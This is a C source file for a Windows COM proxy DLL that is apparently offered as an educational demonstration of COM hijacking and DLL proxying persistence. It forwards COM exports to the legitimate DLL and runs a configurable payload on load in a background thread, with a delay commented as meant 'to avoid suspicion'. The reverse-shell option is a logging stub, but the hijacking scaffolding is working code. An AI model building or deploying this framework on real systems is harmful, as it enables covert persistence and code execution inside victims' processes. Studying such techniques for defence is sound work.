/**
 * proxy.c - COM Proxy DLL Implementation
 * 
 * Educational purpose: Understanding COM hijacking, DLL proxying,
 * and Windows persistence mechanisms for security research.
 * 
 * This DLL demonstrates two methods for forwarding exports:
 *   Method A: Using .def file with explicit forwarding syntax
 *   Method B: Manual trampoline functions using GetProcAddress
 * 
 * [WARNING] Use only in authorized environments for legitimate
 * security auditing, penetration testing, or educational purposes.
 * Unauthorized use may violate computer crime laws.
 * 
 * Compilation:
 *   MinGW: gcc -shared -o proxy.dll proxy.c -luser32 -lshell32
 *   MSVC:  cl /LD proxy.c user32.lib shell32.lib
 */

#define WIN32_LEAN_AND_MEAN
#define _CRT_SECURE_NO_WARNINGS

#include "proxy.h"
#include <shlwapi.h>

/* ============================================================================
 * Global State
 * ============================================================================ */

static ProxyState g_state = {0};
static WCHAR g_expandedDllPath[MAX_PATH] = {0};
static WCHAR g_logPath[MAX_PATH] = {0};

/* ============================================================================
 * Utility Functions
 * ============================================================================ */

/**
 * Check if a file exists
 */
BOOL FileExistsW(LPCWSTR path)
{
    DWORD attrib = GetFileAttributesW(path);
    return (attrib != INVALID_FILE_ATTRIBUTES && 
            !(attrib & FILE_ATTRIBUTE_DIRECTORY));
}

/**
 * Expand environment variables in a path string
 * Handles %VAR%, %SystemRoot%, %windir%, etc.
 */
BOOL ExpandEnvironmentPath(LPCWSTR src, LPWSTR dest, DWORD destSize)
{
    if (!src || !dest || destSize == 0)
        return FALSE;
    
    DWORD result = ExpandEnvironmentStringsW(src, dest, destSize);
    
    if (result == 0 || result > destSize)
    {
        /* Expansion failed or buffer too small, copy as-is */
        wcsncpy_s(dest, destSize, src, _TRUNCATE);
        return FALSE;
    }
    
    return TRUE;
}

/**
 * Get human-readable error message for GetLastError()
 * Returns pointer to static buffer - not thread-safe
 */
LPCWSTR GetLastErrorString(void)
{
    static WCHAR errorMsg[512] = {0};
    DWORD err = GetLastError();
    
    if (err == 0)
        return L"No error";
    
    FormatMessageW(
        FORMAT_MESSAGE_FROM_SYSTEM | FORMAT_MESSAGE_IGNORE_INSERTS,
        NULL,
        err,
        MAKELANGID(LANG_NEUTRAL, SUBLANG_DEFAULT),
        errorMsg,
        sizeof(errorMsg) / sizeof(WCHAR),
        NULL
    );
    
    /* Remove trailing newlines */
    size_t len = wcslen(errorMsg);
    while (len > 0 && (errorMsg[len-1] == L'\n' || errorMsg[len-1] == L'\r'))
        errorMsg[--len] = L'\0';
    
    return errorMsg;
}

/**
 * Logging function - writes to file and/or OutputDebugString
 */
VOID LogMessage(LPCWSTR format, ...)
{
#if ENABLE_LOGGING
    va_list args;
    WCHAR buffer[1024];
    WCHAR timestamp[64];
    SYSTEMTIME st;
    FILE* f = NULL;
    
    /* Get timestamp */
    GetLocalTime(&st);
    swprintf_s(timestamp, sizeof(timestamp)/sizeof(WCHAR),
               L"[%04d-%02d-%02d %02d:%02d:%02d] ",
               st.wYear, st.wMonth, st.wDay,
               st.wHour, st.wMinute, st.wSecond);
    
    /* Build message */
    va_start(args, format);
    vswprintf_s(buffer, sizeof(buffer)/sizeof(WCHAR), format, args);
    va_end(args);
    
    /* Output to debugger */
    OutputDebugStringW(timestamp);
    OutputDebugStringW(buffer);
    OutputDebugStringW(L"\n");
    
    /* Append to log file */
    if (g_logPath[0] != L'\0')
    {
        errno_t err = _wfopen_s(&f, g_logPath, L"a, ccs=UTF-8");
        if (err == 0 && f != NULL)
        {
            fwprintf(f, L"%s%s\n", timestamp, buffer);
            fclose(f);
        }
    }
#else
    (void)format;
#endif
}

/* ============================================================================
 * Payload Execution Functions
 * ============================================================================ */

/**
 * Execute the configured payload
 * Returns TRUE on success, FALSE on failure
 */
BOOL ExecutePayload(void)
{
    BOOL result = FALSE;
    
#if PAYLOAD_TYPE == 0
    /* MessageBox payload */
    int mbResult = MessageBoxW(NULL, 
                               L##MESSAGEBOX_TEXT,
                               L##MESSAGEBOX_TITLE,
                               MB_OK | MB_ICONINFORMATION);
    result = (mbResult != 0);
    
    if (!result)
    {
        LogMessage(L"[ERROR] MessageBox failed: %s", GetLastErrorString());
    }
    else
    {
        LogMessage(L"[INFO] MessageBox payload executed successfully");
    }
    
#elif PAYLOAD_TYPE == 1
    /* Reverse shell stub - educational demonstration only */
    /* 
     * [WARNING] This is a simplified stub for educational purposes.
     * A real reverse shell would create a socket, connect to attacker,
     * and spawn cmd.exe with redirected I/O.
     * 
     * Implementing full reverse shell functionality is beyond the scope
     * of this educational example and may be illegal without authorization.
     */
    LogMessage(L"[INFO] Reverse shell payload triggered (stub - educational only)");
    LogMessage(L"[WARNING] Full reverse shell implementation omitted for legal compliance");
    
    /* Demonstration: Show process info */
    DWORD pid = GetCurrentProcessId();
    WCHAR processName[MAX_PATH] = {0};
    HANDLE hProcess = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
    
    if (hProcess)
    {
        DWORD size = sizeof(processName);
        if (QueryFullProcessImageNameW(hProcess, 0, processName, &size))
        {
            LogMessage(L"[INFO] Running in process: %s (PID: %lu)", processName, pid);
        }
        CloseHandle(hProcess);
    }
    
    result = TRUE;
    
#elif PAYLOAD_TYPE == 2
    /* No payload - just logging */
    LogMessage(L"[INFO] Proxy DLL loaded (no payload configured)");
    result = TRUE;
    
#else
    LogMessage(L"[ERROR] Unknown payload type: %d", PAYLOAD_TYPE);
    result = FALSE;
#endif
    
    return result;
}

/**
 * Thread function for executing payload asynchronously
 * Prevents blocking DllMain during DLL_PROCESS_ATTACH
 */
DWORD WINAPI PayloadThread(LPVOID lpParam)
{
    (void)lpParam;
    
    LogMessage(L"[INFO] Payload thread started");
    
    /* Small delay to avoid suspicion */
    Sleep(100);
    
    ExecutePayload();
    
    LogMessage(L"[INFO] Payload thread exiting");
    return 0;
}

/* ============================================================================
 * Initialization and Cleanup
 * ============================================================================ */

/**
 * Initialize the proxy DLL
 * Called from DllMain during DLL_PROCESS_ATTACH
 */
BOOL ProxyInitialize(void)
{
    BOOL success = TRUE;
    
    /* Initialize critical section */
    InitializeCriticalSectionAndSpinCount(&g_state.cs, 0x400);
    
    /* Expand log path */
    ExpandEnvironmentPath(LOG_FILE_PATH, g_logPath, MAX_PATH);
    LogMessage(L"[INFO] ========================================");
    LogMessage(L"[INFO] Proxy DLL Initializing");
    LogMessage(L"[INFO] Log file: %s", g_logPath);
    
    /* Expand legitimate DLL path */
    if (!ExpandEnvironmentPath(LEGIT_DLL_PATH, g_expandedDllPath, MAX_PATH))
    {
        LogMessage(L"[WARNING] Environment expansion failed, using original path");
        wcsncpy_s(g_expandedDllPath, MAX_PATH, LEGIT_DLL_PATH, _TRUNCATE);
    }
    
    LogMessage(L"[INFO] Legitimate DLL: %s", g_expandedDllPath);
    
    /* Check if legitimate DLL exists */
    if (!FileExistsW(g_expandedDllPath))
    {
        LogMessage(L"[ERROR] Legitimate DLL not found: %s", g_expandedDllPath);
        LogMessage(L"[WARNING] Forwarded exports will fail until DLL is available");
        success = FALSE;
    }
    else
    {
        LogMessage(L"[INFO] Legitimate DLL exists");
    }
    
    /* Load the legitimate DLL */
    g_state.hLegitDll = LoadLibraryW(g_expandedDllPath);
    
    if (g_state.hLegitDll == NULL)
    {
        LogMessage(L"[ERROR] LoadLibraryW failed: %s", GetLastErrorString());
        LogMessage(L"[WARNING] All forwarded exports will return error codes");
        success = FALSE;
    }
    else
    {
        LogMessage(L"[INFO] Legitimate DLL loaded successfully (handle: %p)", 
                   (void*)g_state.hLegitDll);
        
        /* Cache function pointers for Method B */
        g_state.pfnDllCanUnloadNow = (PFN_DllCanUnloadNow)
            GetProcAddress(g_state.hLegitDll, "DllCanUnloadNow");
        g_state.pfnDllGetClassObject = (PFN_DllGetClassObject)
            GetProcAddress(g_state.hLegitDll, "DllGetClassObject");
        g_state.pfnDllRegisterServer = (PFN_DllRegisterServer)
            GetProcAddress(g_state.hLegitDll, "DllRegisterServer");
        g_state.pfnDllUnregisterServer = (PFN_DllUnregisterServer)
            GetProcAddress(g_state.hLegitDll, "DllUnregisterServer");
        g_state.pfnDllInstall = (PFN_DllInstall)
            GetProcAddress(g_state.hLegitDll, "DllInstall");
        
        /* Log cached functions */
        LogMessage(L"[INFO] Cached exports:");
        LogMessage(L"[INFO]   DllCanUnloadNow:     %p", (void*)g_state.pfnDllCanUnloadNow);
        LogMessage(L"[INFO]   DllGetClassObject:   %p", (void*)g_state.pfnDllGetClassObject);
        LogMessage(L"[INFO]   DllRegisterServer:   %p", (void*)g_state.pfnDllRegisterServer);
        LogMessage(L"[INFO]   DllUnregisterServer: %p", (void*)g_state.pfnDllUnregisterServer);
        LogMessage(L"[INFO]   DllInstall:          %p", (void*)g_state.pfnDllInstall);
    }
    
    g_state.bInitialized = TRUE;
    
    /* Execute payload */
#if RUN_PAYLOAD_IN_THREAD
    /* Run payload in separate thread to avoid blocking DllMain */
    HANDLE hThread = CreateThread(NULL, 0, PayloadThread, NULL, 0, NULL);
    if (hThread)
    {
        LogMessage(L"[INFO] Payload started in thread (not waiting for completion)");
        CloseHandle(hThread);
        /* Don't wait - let it run asynchronously */
    }
    else
    {
        LogMessage(L"[ERROR] Failed to create payload thread: %s", GetLastErrorString());
        /* Fallback: execute synchronously */
        ExecutePayload();
    }
#else
    /* Execute payload synchronously */
    ExecutePayload();
#endif
    
    g_state.bPayloadExecuted = TRUE;
    LogMessage(L"[INFO] Proxy DLL initialization complete");
    
    return success;
}

/**
 * Cleanup the proxy DLL
 * Called from DllMain during DLL_PROCESS_DETACH
 */
VOID ProxyCleanup(void)
{
    EnterCriticalSection(&g_state.cs);
    
    LogMessage(L"[INFO] Proxy DLL cleaning up");
    
    /* Free the legitimate DLL */
    if (g_state.hLegitDll != NULL)
    {
        LogMessage(L"[INFO] Freeing legitimate DLL (handle: %p)", 
                   (void*)g_state.hLegitDll);
        FreeLibrary(g_state.hLegitDll);
        g_state.hLegitDll = NULL;
    }
    
    /* Clear cached pointers */
    g_state.pfnDllCanUnloadNow = NULL;
    g_state.pfnDllGetClassObject = NULL;
    g_state.pfnDllRegisterServer = NULL;
    g_state.pfnDllUnregisterServer = NULL;
    g_state.pfnDllInstall = NULL;
    
    g_state.bInitialized = FALSE;
    
    LeaveCriticalSection(&g_state.cs);
    DeleteCriticalSection(&g_state.cs);
    
    LogMessage(L"[INFO] Proxy DLL cleanup complete");
    LogMessage(L"[INFO] ========================================");
}

/* ============================================================================
 * Method B: Manual Trampoline Functions
 * These functions forward calls to the legitimate DLL
 * Used when compiling without .def file forwarding
 * ============================================================================ */

/**
 * Forward DllCanUnloadNow
 */
HRESULT STDAPICALLTYPE Proxy_DllCanUnloadNow(void)
{
    if (g_state.pfnDllCanUnloadNow != NULL)
    {
        return g_state.pfnDllCanUnloadNow();
    }
    
    LogMessage(L"[WARNING] DllCanUnloadNow called but legitimate DLL not loaded");
    return S_FALSE; /* Safe default */
}

/**
 * Forward DllGetClassObject
 */
HRESULT STDAPICALLTYPE Proxy_DllGetClassObject(REFCLSID rclsid, REFIID riid, LPVOID* ppv)
{
    if (g_state.pfnDllGetClassObject != NULL && ppv != NULL)
    {
        return g_state.pfnDllGetClassObject(rclsid, riid, ppv);
    }
    
    LogMessage(L"[WARNING] DllGetClassObject called but legitimate DLL not loaded");
    if (ppv) *ppv = NULL;
    return CLASS_E_CLASSNOTAVAILABLE;
}

/**
 * Forward DllRegisterServer
 */
HRESULT STDAPICALLTYPE Proxy_DllRegisterServer(void)
{
    if (g_state.pfnDllRegisterServer != NULL)
    {
        return g_state.pfnDllRegisterServer();
    }
    
    LogMessage(L"[WARNING] DllRegisterServer called but legitimate DLL not loaded");
    return E_FAIL;
}

/**
 * Forward DllUnregisterServer
 */
HRESULT STDAPICALLTYPE Proxy_DllUnregisterServer(void)
{
    if (g_state.pfnDllUnregisterServer != NULL)
    {
        return g_state.pfnDllUnregisterServer();
    }
    
    LogMessage(L"[WARNING] DllUnregisterServer called but legitimate DLL not loaded");
    return E_FAIL;
}

/**
 * Forward DllInstall
 */
HRESULT STDAPICALLTYPE Proxy_DllInstall(BOOL bInstall, LPCWSTR cmd)
{
    if (g_state.pfnDllInstall != NULL)
    {
        return g_state.pfnDllInstall(bInstall, cmd);
    }
    
    LogMessage(L"[WARNING] DllInstall called but legitimate DLL not loaded");
    return E_FAIL;
}

/* ============================================================================
 * DLL Entry Point
 * ============================================================================ */

/**
 * Main DLL entry point
 * Handles process/thread attach/detach events
 */
BOOL APIENTRY DllMain(HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved)
{
    (void)lpReserved;
    
    switch (ul_reason_for_call)
    {
        case DLL_PROCESS_ATTACH:
            /* Disable thread library calls for performance */
            DisableThreadLibraryCalls(hModule);
            
            LogMessage(L"[INFO] DLL_PROCESS_ATTACH received");
            LogMessage(L"[INFO] Module handle: %p", (void*)hModule);
            
            /* Initialize proxy (may execute payload) */
            return ProxyInitialize();
            
        case DLL_THREAD_ATTACH:
            /* Just return TRUE - no action needed */
            LogMessage(L"[DEBUG] DLL_THREAD_ATTACH");
            return TRUE;
            
        case DLL_THREAD_DETACH:
            /* Just return TRUE - no action needed */
            LogMessage(L"[DEBUG] DLL_THREAD_DETACH");
            return TRUE;
            
        case DLL_PROCESS_DETACH:
            LogMessage(L"[INFO] DLL_PROCESS_DETACH received");
            
            /* Cleanup resources */
            ProxyCleanup();
            return TRUE;
            
        default:
            return TRUE;
    }
}

/* ============================================================================
 * Additional Exports (if needed by specific COM interfaces)
 * ============================================================================ */

/* 
 * Add any additional exports your target DLL requires.
 * These can be forwarded via Method A (.def file) or Method B (trampolines).
 *
 * Example stub for custom exports:
 * 
 * HRESULT STDAPICALLTYPE CustomExport(void)
 * {
 *     static PFN_CustomExport pfn = NULL;
 *     
 *     if (pfn == NULL && g_state.hLegitDll != NULL)
 *     {
 *         pfn = (PFN_CustomExport)GetProcAddress(g_state.hLegitDll, "CustomExport");
 *     }
 *     
 *     if (pfn != NULL)
 *         return pfn();
 *     
 *     return E_FAIL;
 * }
 */
